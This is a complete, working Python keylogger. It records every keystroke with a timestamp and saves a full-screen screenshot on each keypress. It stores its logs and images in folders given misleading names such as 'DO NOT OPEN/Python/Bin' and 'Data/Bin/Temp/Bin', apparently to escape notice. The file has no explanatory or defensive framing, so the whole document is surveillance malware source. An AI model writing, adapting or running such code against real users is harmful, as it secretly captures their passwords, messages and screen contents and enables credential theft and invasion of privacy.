import time
import keyboard as kb
import os
from PIL import ImageGrab

directory1 = r'Important/App/Files/DO NOT OPEN/Python/Bin'
directory2 = r'Important/Data/Bin/Temp/Bin'
screenshot_dir = directory1

os.makedirs(directory1, exist_ok=True)
os.makedirs(directory2, exist_ok=True)

log_file = os.path.join(directory1, 'Python Logs.txt')
data_file = os.path.join(directory2, 'Data.txt')

def take_screenshot():
    timestamp = time.strftime("%Y-%m-%d_%H-%M-%S")
    filename = os.path.join(screenshot_dir, f"{timestamp}.png")
    try:
        img = ImageGrab.grab()
        img.save(filename)
    except Exception as e:
        with open(log_file, 'a') as log:
            log.write(f"Screenshot failed: {e}\n")

def keylog():
    with open(log_file, 'a') as LOG:
        LOG.write("\n-LOG STARTED- " + time.ctime() + "\n")
        LOG.flush()

        def on_press(event):
            now = time.ctime()
            LOG.write(f"{now} : {event.name}\n")
            LOG.flush()
            take_screenshot()

        kb.on_press(on_press)
        kb.wait()

if __name__ == "__main__":
    keylog()
